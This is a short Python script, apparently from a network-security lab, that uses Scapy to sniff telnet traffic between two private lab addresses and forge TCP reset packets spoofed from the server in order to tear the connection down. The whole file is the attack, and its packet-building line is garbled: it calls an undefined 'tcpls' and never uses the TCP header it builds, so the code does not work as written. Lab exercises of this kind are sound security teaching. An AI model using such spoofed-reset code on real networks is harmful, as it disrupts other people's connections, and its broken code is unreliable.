#! /usr/bin/python3
import sys
from scapy.all import *


def spoof(pkt):
    old_tcp = pkt[TCP]

    ip = IP(src="10.9.0.6", dst="10.9.0.5")
    tcp = TCP(sport=23, dport=old_tcp.sport, flags="R", seq=old_tcp.ack)
    pkt = ip / tcpls(pkt)
    send(pkt, verbose=0)


myFilter = "tcp and src host 10.9.0.6 and dst host 10.9.0.5 and dst port 23"
sniff(filter=myFilter, prn=spoof)
